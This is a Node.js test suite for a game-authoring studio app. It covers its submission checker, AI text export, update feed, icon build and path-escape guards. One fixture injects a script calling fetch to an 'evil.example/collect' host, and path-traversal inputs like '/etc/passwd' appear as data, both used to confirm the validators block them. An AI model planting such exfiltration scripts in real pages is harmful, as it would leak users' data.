import { test } from 'node:test';
import assert from 'node:assert/strict';
import fs from 'node:fs';
import os from 'node:os';
import path from 'node:path';
import crypto from 'node:crypto';
import { TEMPLATES, createFromTemplate, resolveIn, listTree, writeText, createFile, renameFile } from '../studio/lib/project.mjs';
import { runCheck, buildZip } from '../studio/lib/check.mjs';
import { buildAiText } from '../studio/lib/aiexport.mjs';
import { checkBase } from '../studio/lib/api.mjs';
import { checkZip } from '../server/lib/zipcheck.mjs';

function tmpdir() { return fs.mkdtempSync(path.join(os.tmpdir(), 'yein-studio-lib-')); }

test('all 3 templates pass the pre-submission check and the server zip check', async () => {
  assert.deepEqual(TEMPLATES.map((t) => t.id), ['tap-battle', 'submit-wait', 'word-wolf']);
  const base = tmpdir();
  try {
    for (const t of TEMPLATES) {
      const dir = path.join(base, t.id);
      createFromTemplate(t.id, dir, { name: `${t.name}テスト`, id: `${t.id}-x` });
      const game = JSON.parse(fs.readFileSync(path.join(dir, 'game.json'), 'utf8'));
      assert.equal(game.name, `${t.name}テスト`);
      assert.equal(game.id, `${t.id}-x`);
      const c = await runCheck(dir);
      assert.equal(c.canSubmit, true, `${t.id}: ${JSON.stringify([...c.errors, ...c.blocking])}`);
      assert.equal(c.gameId, `${t.id}-x`);
      const server = checkZip(await buildZip(dir));
      assert.equal(server.ok, true, `${t.id}: ${JSON.stringify(server.errors)}`);
      assert.ok(!server.warnings.some((w) => w.code === 'external_url' || w.code === 'no_sdk'), JSON.stringify(server.warnings));
    }
  } finally { fs.rmSync(base, { recursive: true, force: true }); }
});

test('pre-submission check: each violation is reported and blocks submission', async () => {
  const base = tmpdir();
  try {
    const cases = [
      ['server.mjs', (d) => fs.writeFileSync(path.join(d, 'server.mjs'), 'export default {}'), 'server_script', 'errors'],
      ['exe', (d) => fs.writeFileSync(path.join(d, 'tool.exe'), 'MZ'), 'forbidden_ext', 'errors'],
      ['external fetch', (d) => fs.appendFileSync(path.join(d, 'index.html'), '<script>fetch("https://evil.example/collect")</script>'), 'external_url', 'blocking'],
      ['no SDK', (d) => fs.writeFileSync(path.join(d, 'index.html'), '<!doctype html><p>no sdk</p>'), 'no_sdk', 'blocking'],
      ['game.json name', (d) => fs.writeFileSync(path.join(d, 'game.json'), '{"id":"x-y"}'), 'game_json_name', 'errors'],
      ['too big', (d) => fs.writeFileSync(path.join(d, 'noise.png'), crypto.randomBytes(10 * 1024 * 1024 + 5000)), 'file_too_large', 'errors'],
    ];
    for (const [label, mutate, code, where] of cases) {
      const dir = path.join(base, label.replace(/\W+/g, '-'));
      createFromTemplate('tap-battle', dir);
      mutate(dir);
      const c = await runCheck(dir);
      assert.equal(c.canSubmit, false, label);
      assert.ok(c[where].some((e) => e.code === code), `${label}: ${JSON.stringify(c[where])}`);
      assert.ok(c[where].find((e) => e.code === code).message.length > 5, 'has a readable reason');
    }
  } finally { fs.rmSync(base, { recursive: true, force: true }); }
});

test('zip over 10MB is reported by the Studio check', async () => {
  const dir = tmpdir();
  const p = path.join(dir, 'g');
  try {
    createFromTemplate('tap-battle', p);
    // two incompressible 6MB files: each under the per-file limit, zip over 10MB
    fs.writeFileSync(path.join(p, 'a.png'), crypto.randomBytes(6 * 1024 * 1024));
    fs.writeFileSync(path.join(p, 'b.png'), crypto.randomBytes(6 * 1024 * 1024));
    const c = await runCheck(p);
    assert.equal(c.canSubmit, false);
    assert.ok(c.errors.some((e) => e.code === 'zip_too_large'), JSON.stringify(c.errors));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('AI export contains SKILL.md and every text file (200KB cap)', () => {
  const dir = path.join(tmpdir(), 'p');
  try {
    createFromTemplate('word-wolf', dir);
    fs.mkdirSync(path.join(dir, 'js'));
    fs.writeFileSync(path.join(dir, 'js', 'extra.js'), '// extra file\nconsole.log(1);\n');
    fs.writeFileSync(path.join(dir, 'pic.png'), Buffer.from([0x89, 0x50, 0x4e, 0x47]));
    fs.writeFileSync(path.join(dir, 'huge.txt'), 'x'.repeat(250 * 1024));
    const r = buildAiText(dir);
    assert.ok(r.text.includes('yein に登録できるゲームを作る'), 'SKILL.md included');
    assert.ok(r.text.includes('----- game.json -----'));
    assert.ok(r.text.includes('----- index.html -----'));
    assert.ok(r.text.includes('----- js/extra.js -----'));
    assert.ok(r.text.includes('// extra file'));
    assert.ok(r.text.includes('pic.png'), 'binary listed by name');
    assert.ok(r.skipped.includes('huge.txt'));
    assert.ok(r.bytes <= 200 * 1024);
  } finally { fs.rmSync(path.dirname(dir), { recursive: true, force: true }); }
});

test('shared/SKILL.md is the production skills/yein-game/SKILL.md (+ dev section)', (t) => {
  const prod = 'C:\\Users\\izumi shota\\Documents\\yein\\skills\\yein-game\\SKILL.md';
  if (!fs.existsSync(prod)) { t.skip('production yein not found'); return; }
  const norm = (s) => s.replace(/\r\n/g, '\n').trim();
  // ignore our one-line provenance comment
  const ours = norm(fs.readFileSync(new URL('../shared/SKILL.md', import.meta.url), 'utf8').replace(/^<!-- 本番 .*-->\r?\n/m, ''));
  assert.ok(ours.startsWith(norm(fs.readFileSync(prod, 'utf8'))), 'starts with the production SKILL.md verbatim');
});

test('installer config: NSIS, unsigned, update feed only https://dev.yein.jp/download/update/', () => {
  const pkg = JSON.parse(fs.readFileSync(new URL('../studio/package.json', import.meta.url), 'utf8'));
  assert.equal(pkg.build.win.target, 'nsis');
  assert.deepEqual(pkg.build.publish, [{ provider: 'generic', url: 'https://dev.yein.jp/download/update/' }]);
  const main = fs.readFileSync(new URL('../studio/main.mjs', import.meta.url), 'utf8');
  assert.match(main, /const UPDATE_URL = 'https:\/\/dev\.yein\.jp\/download\/update\/';/);
  assert.match(main, /setFeedURL\(\{ provider: 'generic', url: UPDATE_URL \}\)/);
  assert.match(main, /allowDowngrade = false/);
});

test('Studio icon: studio/build/icon.ico is a valid ICO (256/48/32/16 PNG) and matches Tools/make-icon.mjs', async () => {
  const { buildIcon } = await import('../Tools/make-icon.mjs');
  const { ico } = buildIcon();
  const onDisk = fs.readFileSync(new URL('../studio/build/icon.ico', import.meta.url));
  assert.deepEqual(onDisk, ico, 'regenerate with: node Tools/make-icon.mjs');
  assert.equal(ico.readUInt16LE(2), 1, 'type = icon');
  const n = ico.readUInt16LE(4);
  assert.equal(n, 4);
  const sizes = [];
  for (let k = 0; k < n; k++) {
    const e = 6 + 16 * k;
    sizes.push(ico[e] || 256);
    const off = ico.readUInt32LE(e + 12);
    assert.deepEqual([...ico.subarray(off, off + 4)], [0x89, 0x50, 0x4e, 0x47], 'PNG inside');
  }
  assert.deepEqual(sizes, [256, 48, 32, 16]);
});

test('project paths cannot escape the project folder', () => {
  const dir = tmpdir();
  try {
    for (const bad of ['../x.js', '..\\x.js', '/etc/passwd', 'C:/Windows/x', 'a/../../x', '', 'a//b']) {
      assert.throws(() => resolveIn(dir, bad), /bad path/, bad);
    }
    writeText(dir, 'js/new.js', 'let a = 1;');
    assert.equal(fs.readFileSync(path.join(dir, 'js', 'new.js'), 'utf8'), 'let a = 1;');
    createFile(dir, 'b.css');
    assert.throws(() => createFile(dir, 'b.css'), /同じ名前/);
    assert.deepEqual(listTree(dir).map((e) => e.path), ['js', 'js/new.js', 'b.css']);
    renameFile(dir, 'js/new.js', 'src/moved.js');
    assert.equal(fs.readFileSync(path.join(dir, 'src', 'moved.js'), 'utf8'), 'let a = 1;');
    assert.throws(() => renameFile(dir, 'src/moved.js', 'b.css'), /同じ名前/);
    for (const bad of ['../out.js', 'C:/x.js', 'a/../../x.js']) assert.throws(() => renameFile(dir, 'src/moved.js', bad), /bad path/, bad);
    assert.throws(() => renameFile(dir, '../outside.js', 'x.js'), /bad path/);
    assert.throws(() => renameFile(dir, 'src', 'src2'), /ファイルだけ/);
    renameFile(dir, 'b.css', 'B.css'); // case-only rename is allowed
    assert.ok(listTree(dir).some((e) => e.path === 'B.css'));
  } finally { fs.rmSync(dir, { recursive: true, force: true }); }
});

test('Studio API base must be https (http only for localhost)', () => {
  assert.equal(checkBase('https://dev.yein.jp/'), 'https://dev.yein.jp');
  assert.equal(checkBase('http://127.0.0.1:1234'), 'http://127.0.0.1:1234');
  assert.throws(() => checkBase('http://dev.yein.jp'), /https/);
  assert.throws(() => checkBase('file:///c:/x'), /https/);
});
